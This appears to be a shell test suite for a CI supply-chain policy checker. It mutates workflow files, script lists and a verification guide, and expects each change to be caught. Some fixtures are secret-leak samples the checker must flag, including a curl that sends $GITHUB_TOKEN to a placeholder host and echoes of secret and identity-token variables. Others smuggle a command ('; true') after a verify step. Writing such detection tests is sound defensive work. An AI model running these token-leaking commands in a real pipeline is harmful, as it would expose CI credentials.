scm sc_iso     "$SRI"'; j["steps"][i]["run"] = sr.replace("python3 -I -B", "python3")'                              'sign-records step must be exactly' "AC1 sign-records not isolated"
scm sc_flat    'j["steps"] = [s for s in j["steps"] if "staged/ubuntu-24.04 " not in s.get("run", "")]; j["steps"].insert(-2, {"run": "bash bin/witness-sign-staged.sh staged signed"})' 'sign each runner' "AC1 one signing step over the flat staged folder (the check stage stages one tree per runner)"
scm sc_one     'j["steps"] = [s for s in j["steps"] if "staged/ubuntu-24.04 " not in s.get("run", "")]'      'sign each runner'      "AC1 the runner's staged tree is not signed"
scm sc_awsinst 'j["steps"].insert(-4, {"run": "bash bin/install-scanner.sh aws-cli"})'                                  ''                      "R2 sign-check installs the aws CLI (the runner has /usr/local/bin/aws): the install line is not an allowed run"
scm sc_signarm 'j["steps"].insert(-2, {"run": "bash bin/witness-sign-staged.sh staged/ubuntu-24.04-arm signed/ubuntu-24.04-arm"})' 'sign each runner' "AC12 a signing step for the arm chip's staged tree (there is none)"
scm sc_early   'k = [n for n, s in enumerate(j["steps"]) if "witness-sign-staged" in s.get("run", "")][0]; s = j["steps"].pop(k); j["steps"].insert(1, s)' 'sign after sign-records' "AC1 a signing step before sign-records stages anything"
scm sc_noup    'j["steps"] = [s for s in j["steps"] if s.get("with", {}).get("name") != "signed-witness-check-ubuntu-24.04"]' 'must upload exactly' "AC1 the runner's signed records are not uploaded"
scm sc_uparm   'j["steps"].insert(-1, {"uses": j["steps"][-1]["uses"], "with": {"name": "signed-witness-check-ubuntu-24.04-arm", "path": "signed/ubuntu-24.04-arm"}})' 'must upload exactly' "AC12 the arm chip's signed records uploaded as well"
scm sc_uppath  'j["steps"][-2]["with"]["path"] = "signed"'                                                     'must upload exactly'   "AC1 the runner's signed records uploaded from the whole signed folder"
scm sc_upname  'j["steps"][-2]["with"]["name"] = "signed-witness-check"'                                        'must upload exactly'   "AC1 the signed records uploaded under the old name"
scm sc_cmd     'j["steps"].insert(-2, {"run": "gh release create x"})'                                          'not listed'            "AC1 an unlisted command in sign-check"
# ---- REQ-CHAIN-006-AC1: the per-chip and per-phase Check files are gone ----
om() { # om NAME SETUP WORD LABEL: a copy of the clean tree with SETUP run in it
  mkdir -p "$work/$1"; cp -R "$work/old/." "$work/$1/"; (cd "$work/$1" && eval "$2")
  expect caught "$4" "$3" oldcheck "$work/$1"; }
om o_stage   'touch bin/check-stage.sh'                                                         'check-stage.sh still exists'        "AC1 bin/check-stage.sh is back"
om o_scan    'touch bin/check-phase-scanners.sh'                                                'check-phase-scanners.sh still'      "AC1 a per-phase target is back (scanners)"
om o_arm     'touch bin/check-phase-arm64.sh'                                                   'check-phase-arm64.sh still'         "AC1 the arm64 target is back"
om o_sv      'touch .github/workflows/stage-verify.yml'                                         'stage-verify.yml still exists'      "AC1 the reusable Check stage workflow is back"
om o_job     'printf "jobs:\n  check-arm64:\n    runs-on: ubuntu-24.04-arm\n" > .github/workflows/release.yml' 'check-arm64'         "AC1 a workflow names the per-chip job check-arm64"
om o_out     'printf "      records-arm64: x\n" >> .github/workflows/release.yml'              'records-arm64'                      "AC1 a workflow names the records-arm64 output"
om o_art     'printf "      name: witness-check-arm64\n" >> .github/workflows/release.yml'     'witness-check-arm64'                "AC1 a workflow uploads witness-check-arm64"
om o_tgt     'printf "      run: bash bin/witnessed-local.sh arm64 bin/check-phase-arm64.sh\n" >> .github/workflows/release.yml' 'check-phase-arm64' "AC1 a workflow runs the arm64 step"
# ---- AC8: plain scripts and the list ---------------------------------------------------------------------------------
pm() { mkdir -p "$work/$1"; cp "$work"/plain/*.sh "$work/$1/"; python3 - "$work/$1/$2" "$3" <<'PY'
import sys
open(sys.argv[1], "a").write(sys.argv[2] + "\n")
PY
  expect caught "$5" "$4" plain "$work/$1"/check-*.sh; }
pm p_cosign  check-scan.sh      'cosign verify "$IMG"'                'cosign'            "AC8 a signing tool in a check script"
pm p_wit     check-scan.sh      'witness verify -p policy.json'       'witness'           "AC8 witness in a check script"
pm p_login   check-fips.sh      'docker login ghcr.io -u u'           'docker login'      "AC8 a registry login"
pm p_secret  check-guide.sh     'echo "$SECRET_KEY"'                  'secret'            "AC8 a secret"
FXD_1='curl -H "Authorization: $GITHUB_TOKEN" x'
pm p_token   check-acceptance.sh "$FXD_1" 'GITHUB_TOKEN' "AC8 the job token"
pm p_idtok   check-scan.sh      'echo "$ACTIONS_ID_TOKEN_REQUEST_URL"' 'ACTIONS_ID_TOKEN'  "AC8 the identity token request"
pm p_snyk    check-scan.sh      'snyk test --severity-threshold=low'  'snyk'               "AC8 Snyk (rescan only, needs a token)"
pm p_attest  check-guide.sh     'gh attestation download x'           'attest'            "AC8 attestation tooling other than verify (Q10)"
pm p_sign    check-guide.sh     'cosign sign "$IMG"'                  'cosign'            "AC8 cosign sign in the guide check (Q10: verify only)"
pm p_attc    check-guide.sh     'cosign attest --predicate p "$IMG"'  'cosign'            "AC8 cosign attest in the guide check (Q10: verify only)"
pm p_upl     check-guide.sh     'cosign upload blob x'                'cosign'            "AC8 cosign upload in the guide check (Q10: verify only)"
pm p_vfx     check-guide.sh     'cosign verify-foo x'                 'cosign'            "AC8 a cosign subcommand that only starts like verify (Q10)"
pm p_vscan   check-scan.sh      'cosign verify "$IMG"'                'cosign'            "AC8 cosign verify in a check script other than the guide check (Q10)"
pv() { mkdir -p "$work/$1"; cp "$work"/plain/*.sh "$work/$1/"; printf '%s\n' "$2" >> "$work/$1/check-guide.sh"; expect ok "$3" "" plain "$work/$1"/check-*.sh; }
pv p_okv     'case "$1 $2" in "cosign verify"|"cosign verify-attestation"|"cosign verify-blob"|"cosign verify-blob-attestation") ;; esac' "AC8 the guide check may name the cosign verify commands (Q10)"
pm p_okg     check-guide.sh     'gh attestation verify "oci://$REF" --owner o' 'attest' \
   "AC8 the guide check may no longer name gh attestation verify (F2: it verifies by identity)"
pm p_com     check-fips.sh      '# cosign sign is not used here'      'cosign'            "AC8 a signer named in a comment (over-reports by design)"
# the two TLS protocol names ExtendedMasterSecret and extended_master_secret are allowed as whole tokens only
pv p_ems1    'openssl s_client -connect h:443 -ExtendedMasterSecret'                    "AC8 the TLS option -ExtendedMasterSecret is not a secret"
pv p_ems2    'grep -q extended_master_secret out.txt'                                   "AC8 the TLS extension name extended_master_secret is not a secret"
pv p_ems3    '# the extended_master_secret extension, as the -ExtendedMasterSecret option names it' "AC8 both TLS names in a comment"
pm p_emsb    check-guide.sh     'echo secret'                                           'secret' "AC8 a bare secret is still caught"
pm p_emss    check-guide.sh     'echo "$SIGNING_SECRET"'                                'secret' "AC8 SIGNING_SECRET is still caught"
pm p_emsp    check-guide.sh     'echo "${{ secrets.X }}"'                               'secret' "AC8 secrets. is still caught"
pm p_emsn1   check-guide.sh     'x=MyExtendedMasterSecret'                              'secret' "AC8 letters before ExtendedMasterSecret are still caught"
pm p_emsn2   check-guide.sh     'x=ExtendedMasterSecrets'                               'secret' "AC8 letters after ExtendedMasterSecret are still caught"
pm p_emsn3   check-guide.sh     'x=xextended_master_secret'                             'secret' "AC8 a letter before extended_master_secret is still caught"
pm p_emsn4   check-guide.sh     'x=extended_master_secret_x'                            'secret' "AC8 a suffix after extended_master_secret is still caught"
pm p_emsn5   check-guide.sh     'x=ExtendedMasterSecret2'                               'secret' "AC8 a digit after ExtendedMasterSecret is still caught"
pm p_emsn6   check-guide.sh     'extended_master_secret and secret'                     'secret' "AC8 an allowed name beside a bare secret is still caught"
mkdir -p "$work/l" && python3 - "$work/l" <<'PY'
import json, os, sys
w = sys.argv[1]
os.makedirs(w + "/bin", exist_ok=True)
rows = []
for n in ("check-phase", "check-scan", "check-govulncheck", "check-fips", "check-artifacts", "check-acceptance", "check-guide", "acceptance-gradle", "acceptance-gradle-capped",
          "acceptance-maven", "acceptance-maven-capped", "acceptance-egress", "acceptance-k8s", "acceptance-serve"):
    p = f"bin/{n}" + (".py" if n == "check-govulncheck" else ".sh"); open(f"{w}/{p}", "w").write("#!/usr/bin/env bash\nset -euo pipefail\n")
    rows.append({"path": p, "tools": [], "signs": False, "runs": [], "reason": "fixture"})
AM = {"scanners": "bin/check-phase.sh", "acceptance": "bin/check-phase.sh", "runtime": "bin/check-phase.sh", "release-verify": "bin/release-verify.sh", "release-publish": "bin/release-publish.sh", "release-assets": "bin/release-assets.sh", "release-postverify": "bin/release-postverify.sh", "apk": "bin/build-stage-apk.sh"}
rows.append({"path": "bin/witnessed-local.sh", "arg_map": AM})
os.makedirs(w + "/.github/policy", exist_ok=True)
json.dump({"env_names": [], "scripts": rows}, open(w + "/.github/policy/chain-scripts.json", "w"))
PY
expect ok "fixture: all fourteen Check scripts listed with signs: false" "" listed "$work/l/.github/policy/chain-scripts.json" "$work/l"
cp -r "$work/l" "$work/l2"; python3 - "$work/l2" <<'PY'
import json, sys
p = sys.argv[1] + "/.github/policy/chain-scripts.json"; d = json.load(open(p)); d["scripts"] = d["scripts"][1:]; json.dump(d, open(p, "w"))
PY
expect caught "AC8 a check script not listed" "not listed" listed "$work/l2/.github/policy/chain-scripts.json" "$work/l2"
cp -r "$work/l" "$work/l4"; python3 - "$work/l4" <<'PY'
import json, sys
p = sys.argv[1] + "/.github/policy/chain-scripts.json"; d = json.load(open(p)); d["scripts"][2]["signs"] = "other"; json.dump(d, open(p, "w"))
PY
expect caught "AC8 a check script listed as a signer" "signs: false" listed "$work/l4/.github/policy/chain-scripts.json" "$work/l4"
lm_() { # lm_ NAME PYTHON WORD LABEL: chain-scripts.json of the known-good fixture changed by PYTHON (d is the document)
  cp -r "$work/l" "$work/$1"; python3 - "$work/$1" "$2" <<'PY'
import json, sys
p = sys.argv[1] + "/.github/policy/chain-scripts.json"; d = json.load(open(p)); exec(sys.argv[2]); json.dump(d, open(p, "w"))
PY
  expect caught "$4" "$3" listed "$work/$1/.github/policy/chain-scripts.json" "$work/$1"; }
lm_ l5 'd["scripts"].append({"path": "bin/check-stage.sh", "sha256": "0", "signs": False})' 'still has a row' "AC1 a row for the gone bin/check-stage.sh"
lm_ l6 'd["scripts"].append({"path": "bin/check-phase-arm64.sh", "sha256": "0", "signs": False})' 'still has a row' "AC1 a row for the gone bin/check-phase-arm64.sh"
lm_ l7 'd["scripts"][-1]["arg_map"]["scanners"] = "bin/check-phase-scanners.sh"' 'must map scanners to bin/check-phase.sh' "AC1 witnessed-local.sh maps the scanners step to a per-phase script"
lm_ l8 'del d["scripts"][-1]["arg_map"]["runtime"]' 'must map runtime to bin/check-phase.sh' "AC1 witnessed-local.sh has no runtime step"
lm_ l9 'd["scripts"][-1]["arg_map"]["arm64"] = "bin/check-phase.sh"' 'no arm64 step' "AC1 witnessed-local.sh has an arm64 step"
lm_ l10 'd["scripts"][-1]["arg_map"]["release-assets"] = "bin/release-sign.sh"' 'must map release-assets to bin/release-assets.sh' "REL-011-AC1 witnessed-local.sh maps release-assets to another script"
lm_ l11 'del d["scripts"][-1]["arg_map"]["release-postverify"]' 'must map release-postverify to bin/release-postverify.sh' "REL-011-AC1 witnessed-local.sh has no release-postverify step"
lm_ l12 'del d["scripts"][-1]["arg_map"]["release-verify"]' 'must map release-verify to bin/release-verify.sh' "REQ-CHAIN-007-AC1 witnessed-local.sh has no release-verify step (the release job runs it there)"
lm_ l13 'd["scripts"][-1]["arg_map"]["release-publish"] = "bin/release-sign.sh"' 'must map release-publish to bin/release-publish.sh' "REQ-CHAIN-007-AC1 witnessed-local.sh maps release-publish to another script"
# ---- AC13 (rule 66): the table of records ------------------------------------------------------------------------------
rm_() { python3 - "$work/records.json" "$work/$1.json" "$2" <<'PY'
import json, sys
d = json.load(open(sys.argv[1])); eval(sys.argv[3], {"d": d}); json.dump(d, open(sys.argv[2], "w"))
PY
  expect caught "$4" "$3" records "$work/$1.json"; }
rm_ r_old   'd["records"].append({"type": "https://fosterstack.com/attestations/acceptance/v1", "claim": "x", "consumer": "release"})' 'acceptance' "AC13 the old custom acceptance record is still in the table"
rm_ r_nocon 'd["records"][0].__setitem__("consumer", "nobody")' 'no row' "AC13 the Witness collection row has no real consumer"
rm_ r_noclm 'd["records"][0].__setitem__("claim", "what was built")' 'no row' "AC13 the Witness collection row does not name Check"
# ---- AC7 (rule 79): listed guide commands are covered by Release's post-publish verification ------------------
# The cannot-run list is the single exact-text list Release reads: valid JSON, rows exactly {command, reason}, no duplicate, each
# command a command of the guide, each one of the verify forms. A valid list satisfies AC7 (the commands run after publishing).
mkdir -p "$work/gl1/docs" "$work/gl2/docs" "$work/gl3/docs" "$work/gl4/docs" "$work/gl5/docs" "$work/gl6/docs" "$work/gl7/docs" "$work/gl8/docs"
for d in gl1 gl2 gl3 gl4 gl5 gl6 gl8; do printf '# guide\n\n```sh\ncosign verify <IMAGE_REF>\n```\n' > "$work/$d/docs/verify-release.md"; done
printf '# guide\n\n```sh\ngh release view v1\n```\n' > "$work/gl7/docs/verify-release.md"
R='"reason": "needs the image in a registry; run right after publishing"'
printf '# guide\n\n```sh\ncosign verify --key release.rsa.pub <IMAGE_REF>\n```\n' > "$work/gl1/docs/verify-release.md"
printf '[{"command": "cosign verify --key release.rsa.pub <IMAGE_REF>", %s}]\n' "$R" > "$work/gl1/docs/verify-release.cannot-run.json"
printf '[]\n' > "$work/gl2/docs/verify-release.cannot-run.json"
printf '[{"command": "cosign verify <IMAGE_REF>", %s}, {"command": "cosign verify <IMAGE_REF>", %s}]\n' "$R" "$R" > "$work/gl4/docs/verify-release.cannot-run.json"
printf '[{"command": "cosign verify <IMAGE_REF>", "reason": " "}]\n' > "$work/gl5/docs/verify-release.cannot-run.json"
printf '[{"command": "cosign verify <OTHER_REF>", %s}]\n' "$R" > "$work/gl6/docs/verify-release.cannot-run.json"
printf '[{"command": "gh release view v1", %s}]\n' "$R" > "$work/gl7/docs/verify-release.cannot-run.json"
printf '[{"command": \n' > "$work/gl8/docs/verify-release.cannot-run.json"
expect ok "AC7 a listed registry command is covered by the post-publish step: a valid cannot-run list satisfies rule 79 (no longer a failure)" "" guidelist "$work/gl1/docs/verify-release.md"
expect ok "fixture: a guide whose cannot-run list is empty satisfies the list check" "" guidelist "$work/gl2/docs/verify-release.md"
expect ok "fixture: a guide with no cannot-run list satisfies the list check" "" guidelist "$work/gl3/docs/verify-release.md"
expect caught "AC7 a missing guide is not a pass" "does not exist" guidelist "$work/gl3/docs/nothing.md"
expect caught "AC7 a command listed twice in the cannot-run list is refused" "twice" guidelist "$work/gl4/docs/verify-release.md"
expect caught "AC7 a cannot-run entry with no reason is refused" "reason" guidelist "$work/gl5/docs/verify-release.md"
expect caught "AC7 a cannot-run entry that is not a command of the guide is refused (stale list)" "not in the guide" guidelist "$work/gl6/docs/verify-release.md"
expect caught "AC7 a cannot-run entry that is not a verify form is refused (Release would refuse it)" "not a verify form" guidelist "$work/gl7/docs/verify-release.md"
expect caught "AC7 an unparsable cannot-run list is refused with a named failure" "not JSON" guidelist "$work/gl8/docs/verify-release.md"
# the structural judge compares the verify form by whole words, as the planner does (cosign verify-evil is not
# cosign verify)
for n in 9 10; do mkdir -p "$work/gl$n/docs"; done
printf '# guide\n\n```sh\ncosign verify-evil <IMAGE_REF>\n```\n' > "$work/gl9/docs/verify-release.md"
printf '[{"command": "cosign verify-evil <IMAGE_REF>", %s}]\n' "$R" > "$work/gl9/docs/verify-release.cannot-run.json"
expect caught "AC7 round 3 a cannot-run entry whose first words only start with a verify form is refused by the structural judge too" "not a verify form" guidelist "$work/gl9/docs/verify-release.md"
GJ="cosign verify <IMAGE_REF> --key release.rsa.pub | jq -e '.[0] | .critical'"
printf '# guide\n\n```sh\n%s\n```\n' "$GJ" > "$work/gl10/docs/verify-release.md"
python3 -c 'import json,sys; json.dump([{"command": sys.argv[1], "reason": "needs the image in a registry; run right after publishing"}], open(sys.argv[2], "w"))' "$GJ" "$work/gl10/docs/verify-release.cannot-run.json"
expect ok "AC7 round 3 a verify form piped to a jq filter that holds a quoted pipe is one verify form (the planner's rule)" "" guidelist "$work/gl10/docs/verify-release.md"
# a rejection by the shared judge is final: a second command after a verify form is refused,
# whatever the judge says about why
mkdir -p "$work/gl11/docs"
printf '# guide\n\n```sh\ncosign verify <IMAGE_REF>; true\n```\n' > "$work/gl11/docs/verify-release.md"
printf '[{"command": "cosign verify <IMAGE_REF>; true", %s}]\n' "$R" > "$work/gl11/docs/verify-release.cannot-run.json"
expect caught "AC7 a cannot-run entry the shared judge rejects (a verify form, then '; true') is refused" \
  "; true" guidelist "$work/gl11/docs/verify-release.md"
# the shared judge's rejection is final, whether it is a split rejection or a policy rejection; a reason never overrides it
for n in 12 13 14; do mkdir -p "$work/gl$n/docs"; done
GA='cosign verify <IMAGE_REF> --key release.rsa.pub; true'
GB='cosign verify <IMAGE_REF>'
GC='cosign verify <IMAGE_REF> --key release.rsa.pub'
glw() { printf '# guide\n\n```sh\n%s\n```\n' "$2" > "$work/$1/docs/verify-release.md"
  python3 -c 'import json,sys; json.dump([{"command": sys.argv[1], "reason": "needs the image in a registry; run right after publishing"}], open(sys.argv[2], "w"))' "$2" "$work/$1/docs/verify-release.cannot-run.json"; }
glw gl12 "$GA"; glw gl13 "$GB"; glw gl14 "$GC"
expect caught "AC7 row 14 a verify form with a key flag then '; true' is refused by the shared judge" "refused by the shared judge" guidelist "$work/gl12/docs/verify-release.md"
expect caught "AC7 row 14 a verify form the judge rejects on policy only (no key flag) is refused by the shared judge" "refused by the shared judge" guidelist "$work/gl13/docs/verify-release.md"
expect caught "AC7 row 14 the policy rejection carries the judge's own reason" "it needs exactly one key flag whose value is release.rsa.pub" guidelist "$work/gl13/docs/verify-release.md"
expect ok "AC7 row 14 a verify form the judge accepts (with the key flag) passes" "" guidelist "$work/gl14/docs/verify-release.md"
# ---- AC10: the old acceptance stages --------------------------------------------------------------------------------
mkdir -p "$work/r/.github/workflows"; cp "$work/release.yml" "$work/r/.github/workflows/release.yml"
expect ok "fixture: none of the old acceptance stages and no call to them" "" removed "$work/r"
cp -r "$work/r" "$work/r2"; : > "$work/r2/.github/workflows/stage-authorize.yml"
expect caught "AC10 stage-authorize.yml still exists" "stage-authorize.yml" removed "$work/r2"
cp -r "$work/r" "$work/r3"; printf '  accept:\n    uses: ./.github/workflows/stage-acceptance-egress.yml\n' >> "$work/r3/.github/workflows/release.yml"
expect caught "AC10 release.yml still calls an old acceptance stage" "stage-acceptance-egress.yml" removed "$work/r3"
cp -r "$work/r" "$work/r4"; printf '  acc:\n    uses: ./.github/workflows/acceptance.yml\n' >> "$work/r4/.github/workflows/release.yml"
expect caught "AC10 release.yml still calls acceptance.yml" "acceptance.yml" removed "$work/r4"
cp -r "$work/r" "$work/r5"; mkdir -p "$work/r5/bin"; : > "$work/r5/bin/authorize-acceptance-check.py"
expect caught "AC10 the custom authorization verifier still exists (rule 65)" "authorize-acceptance-check.py" removed "$work/r5"
cp -r "$work/r" "$work/r6"; mkdir -p "$work/r6/.github/workflows"; printf 'jobs:\n  t:\n    steps:\n      - run: bash bin/authorize-acceptance-check-test.sh\n' > "$work/r6/.github/workflows/ci.yml"
expect caught "AC10 ci.yml still runs the custom authorization verifier's test (rule 65)" "ci.yml" removed "$work/r6"
# rule 61: the Dockerfile, buildx and goreleaser, their Dependabot entry and every reader
mkr() { rm -rf "$work/$1"; cp -r "$work/r" "$work/$1"; mkdir -p "$work/$1/bin" "$work/$1/.github/policy"; }
mkr q1; : > "$work/q1/.goreleaser.yaml"
expect caught "AC10 rule 61: .goreleaser.yaml still exists" ".goreleaser.yaml" removed "$work/q1"
mkr q2; mkdir -p "$work/q2/build/docker"; : > "$work/q2/build/docker/Dockerfile.production"
expect caught "AC10 rule 61: build/docker still exists" "build/docker" removed "$work/q2"
mkr q3; mkdir -p "$work/q3/tools/x"; : > "$work/q3/tools/x/Dockerfile"
expect caught "AC10 rule 61: a Dockerfile anywhere is refused" "tools/x/Dockerfile" removed "$work/q3"
mkr q4; printf 'updates:\n  - package-ecosystem: "docker"\n    directory: "/build/docker"\n' > "$work/q4/.github/dependabot.yml"
expect caught "AC10 rule 61: the Dependabot docker entry is still there" "docker ecosystem" removed "$work/q4"
mkr q5; printf '          grep -h FROM build/docker/Dockerfile.* | sort -u\n' >> "$work/q5/.github/workflows/release.yml"
expect caught "AC10 rule 61: release.yml still reads a Dockerfile" "release.yml names" removed "$work/q5"
mkr q6; printf 'jobs:\n  r:\n    steps:\n      - run: docker buildx imagetools inspect --raw "$ref"\n' > "$work/q6/.github/workflows/main-candidate-rescan.yml"
expect caught "AC10 rule 61: a workflow still reads an image with buildx imagetools" "main-candidate-rescan.yml names" removed "$work/q6"
mkr q7; printf '#!/usr/bin/env bash\ndocker buildx imagetools create --tag x y\n' > "$work/q7/bin/old-script.sh"
expect caught "AC10 rule 61: a script still builds an index with buildx imagetools" "old-script.sh names" removed "$work/q7"
mkr q8; printf '  {"path": ".goreleaser.yaml", "sha256": "0"}\n' > "$work/q8/.github/policy/build-config-files.json"
expect caught "AC10 rule 61: the build-config list still pins .goreleaser.yaml" "build-config-files.json names" removed "$work/q8"
mkr q9; printf 'jobs:\n  r:\n    steps:\n      - run: docker login ghcr.io\n' > "$work/q9/.github/workflows/main-candidate-rescan.yml"
expect caught "AC10 rule 61: the rescan does not read the candidate index with crane by digest" "crane" removed "$work/q9"
RSOK='jobs:\n  r:\n    steps:\n      - run: |\n          ./bin/install-scanner.sh crane\n          ref="ghcr.io/o/cache@${TARGET_DIGEST}"\n          if ! crane manifest "$ref" > /tmp/index.json 2>/tmp/inspect.err; then\n            exit 1\n          fi\n'
mkr q10; printf "$RSOK" > "$work/q10/.github/workflows/main-candidate-rescan.yml"
expect ok "fixture: a rescan that reads the candidate index with the pinned crane, by digest, passes" "" removed "$work/q10"
# the digest reference, the install order and a commented command
mkr q12; printf 'jobs:\n  r:\n    steps:\n      - run: |\n          ./bin/install-scanner.sh crane\n          ref="ghcr.io/o/cache:latest"\n          if ! crane manifest "$ref" > /tmp/index.json 2>/tmp/inspect.err; then\n            exit 1\n          fi\n' > "$work/q12/.github/workflows/main-candidate-rescan.yml"
expect caught "AC10 rule 61: a rescan that reads the candidate by a tag reference is refused" "assigned exactly once" removed "$work/q12"
mkr q13; printf 'jobs:\n  r:\n    steps:\n      - run: |\n          ref="ghcr.io/o/cache@${TARGET_DIGEST}"\n          if ! crane manifest "$ref" > /tmp/index.json 2>/tmp/inspect.err; then\n            exit 1\n          fi\n          ./bin/install-scanner.sh crane\n' > "$work/q13/.github/workflows/main-candidate-rescan.yml"
expect caught "AC10 rule 61: crane manifest before the pinned install of that job is refused" "before the pinned install" removed "$work/q13"
mkr q14; printf 'jobs:\n  r:\n    steps:\n      - run: |\n          ./bin/install-scanner.sh crane\n          # crane manifest "$ref" (commented out)\n          echo nothing\n' > "$work/q14/.github/workflows/main-candidate-rescan.yml"
expect caught "AC10 rule 61: a commented-out crane manifest is not a read of the candidate" "does not read the candidate index" removed "$work/q14"
mkr q19; mkdir -p "$work/q19/tools/x/y"; printf 'MAP = {"goreleaser": "x"}\n' > "$work/q19/tools/x/y/helper.py"
expect caught "AC10 rule 61: a nested script anywhere under tools/ that names goreleaser is a reader" "tools/x/y/helper.py names" removed "$work/q19"
AG=".github/ag"ent      # assembled: the layout check refuses a file outside the agent folder that spells it out
mkr q20; mkdir -p "$work/q20/$AG/auditor"; printf 'run: docker buildx build .\n' > "$work/q20/$AG/auditor/step.sh"
expect caught "AC10 rule 61: a script under the agent folder (outside the judges' own directories) that names buildx is a reader" "auditor/step.sh names" removed "$work/q20"
mkr q21; mkdir -p "$work/q21/$AG/supply-chain"; printf 'MAP = {"buildx": "docker/buildx"}\n' > "$work/q21/$AG/supply-chain/pin-age-check.py"
expect ok "fixture: the supply-chain judges' own tool tables (a documented exclusion) may name the tools they recognise" "" removed "$work/q21"
mkr q22; mkdir -p "$work/q22/$AG/supply-chain"; printf 'import subprocess\nsubprocess.run(["goreleaser", "build"])\n' > "$work/q22/$AG/supply-chain/helper.py"
expect caught "AC10 rule 61: a NEW file in the supply-chain judges' directory that names goreleaser is scanned like any other" "supply-chain/helper.py names" removed "$work/q22"
mkr q23; mkdir -p "$work/q23/$AG/supply-chain"; printf 'import subprocess\nsubprocess.run(["docker", "buildx", "build", "."])\n' > "$work/q23/$AG/supply-chain/pin-age-check.py"
expect caught "AC10 rule 61: a judge file that names buildx beside a way to run a program is a finding (its tables name tools, they never start them)" "starts a program with a removed tool" removed "$work/q23"
mkr q24; printf 'jobs:\n  r:\n    steps:\n      - run: |\n          ./bin/install-scanner.sh crane\n          ref="ghcr.io/o/cache@${TARGET_DIGEST}"\n          if ! crane manifest "$ref" > /tmp/index.json 2>/tmp/inspect.err; then\n            exit 1\n          fi\n          command crane manifest "ghcr.io/o/cache:latest" || true\n' > "$work/q24/.github/workflows/main-candidate-rescan.yml"
expect caught "AC10 rule 61: a second crane form beside the approved manifest read (command crane manifest ... :latest) is refused" "other than the pinned install" removed "$work/q24"
mkr q25; printf 'jobs:\n  r:\n    steps:\n      - run: |\n          ./bin/install-scanner.sh crane\n          ref="ghcr.io/o/cache@${TARGET_DIGEST}"\n          ref="ghcr.io/o/cache:latest"\n          if ! crane manifest "$ref" > /tmp/index.json 2>/tmp/inspect.err; then\n            exit 1\n          fi\n' > "$work/q25/.github/workflows/main-candidate-rescan.yml"
expect caught "AC10 rule 61: the reference reassigned to a tag after the digest assignment is refused" "assigned exactly once" removed "$work/q25"
mkr q26; printf 'jobs:\n  r:\n    steps:\n      - run: |\n          ./bin/install-scanner.sh crane\n          ref="ghcr.io/o/cache@${TARGET_DIGEST}"\n          crane manifest "ghcr.io/o/cache:latest" > /tmp/index.json\n' > "$work/q26/.github/workflows/main-candidate-rescan.yml"
expect caught "AC10 rule 61: a redirected tag-based manifest read is an unrecognised crane form" "other than the pinned install" removed "$work/q26"
mkr q39; printf '#!/bin/sh\ngoreleaser release --clean\n' > "$work/q39/bin/retired-test.sh"
expect caught "AC10 rule 61: a test file whose line starts goreleaser is a finding (tests name the tools in fixtures; none starts one)" "runs a removed tool" removed "$work/q39"
mkr q40; printf '#!/bin/sh\nFOO=1 goreleaser release --clean\n' > "$work/q40/bin/retired-test.sh"
expect caught "AC10 rule 61: a test line whose command word follows a NAME=value word is a plain form (goreleaser)" "runs a removed tool" removed "$work/q40"
mkr q41; printf '#!/bin/sh\ncd x && /usr/local/bin/goreleaser build\n' > "$work/q41/bin/retired-test.sh"
expect caught "AC10 rule 61: a test line whose command word after && is a path-qualified goreleaser is a plain form" "runs a removed tool" removed "$work/q41"
mkr q42; printf '#!/bin/sh\necho "goreleaser is gone"; printf "docker buildx\\n"\n' > "$work/q42/bin/retired-test.sh"
expect ok "fixture: a test that only names the removed tools in a message (the command words are echo and printf) passes" "" removed "$work/q42"
mkr q35; printf 'jobs:\n  r:\n    steps:\n      - run: |\n          ./bin/install-scanner.sh crane\n          ref="ghcr.io/o/cache@${TARGET_DIGEST}"\n          true;ref="ghcr.io/o/cache:latest"\n          if ! crane manifest "$ref" > /tmp/index.json 2>/tmp/inspect.err; then\n            exit 1\n          fi\n' > "$work/q35/.github/workflows/main-candidate-rescan.yml"
expect caught "AC10 rule 61: a reference reset inside a command list (true;ref=...) is counted as a second assignment" "assigned exactly once" removed "$work/q35"
mkr q36; printf 'jobs:\n  r:\n    steps:\n      - run: |\n          ./bin/install-scanner.sh crane\n          ref="ghcr.io/o/cache@${TARGET_DIGEST}"\n          if ! crane manifest "$ref" > /tmp/index.json 2>/tmp/inspect.err; then\n            exit 1\n          fi\n          built_idx="ghcr.io/o/cache:latest"; att_ref="ghcr.io/o/cache:latest"; built_ref=x\n          crane index append "$built_idx" -m "$att_ref" -t "$built_ref"\n' > "$work/q36/.github/workflows/main-candidate-rescan.yml"
expect caught "AC10 rule 61: the index append is not a form of the rescan workflow" "other than the pinned install" removed "$work/q36"
mkr q38; mkdir -p "$work/q38/$AG/supply-chain"; printf 'import os\nos.spawnlp(os.P_WAIT, "goreleaser", "goreleaser", "build")\n' > "$work/q38/$AG/supply-chain/pin-age-check.py"
expect caught "AC10 rule 61: a judge file that starts a removed tool through the spawn family is a finding" "starts a program with a removed tool" removed "$work/q38"
mkr q28; printf 'jobs:\n  r:\n    steps:\n      - run: |\n          ./bin/install-scanner.sh crane\n          ref="ghcr.io/o/cache@${TARGET_DIGEST}"\n          echo checking; crane manifest "ghcr.io/o/cache:latest" > /tmp/x.json\n          if ! crane manifest "$ref" > /tmp/index.json 2>/tmp/inspect.err; then\n            exit 1\n          fi\n' > "$work/q28/.github/workflows/main-candidate-rescan.yml"
expect caught "AC10 rule 61: a tag read after an echo on the same line is refused" "other than the pinned install" removed "$work/q28"
mkr q29; printf 'jobs:\n  r:\n    steps:\n      - run: |\n          ./bin/install-scanner.sh crane\n          ref="ghcr.io/o/cache@${TARGET_DIGEST}"\n          /usr/local/bin/crane manifest "ghcr.io/o/cache:latest" > /tmp/x.json\n          if ! crane manifest "$ref" > /tmp/index.json 2>/tmp/inspect.err; then\n            exit 1\n          fi\n' > "$work/q29/.github/workflows/main-candidate-rescan.yml"
expect caught "AC10 rule 61: a path-qualified crane reading a tag is refused" "other than the pinned install" removed "$work/q29"
mkr q30; printf 'jobs:\n  r:\n    steps:\n      - run: |\n          if false; then\n            ./bin/install-scanner.sh crane\n          fi\n          ref="ghcr.io/o/cache@${TARGET_DIGEST}"\n          if ! crane manifest "$ref" > /tmp/index.json 2>/tmp/inspect.err; then\n            exit 1\n          fi\n' > "$work/q30/.github/workflows/main-candidate-rescan.yml"
expect caught "AC10 rule 61: the pinned install inside a conditional never counts as the install" "inside a conditional or loop" removed "$work/q30"
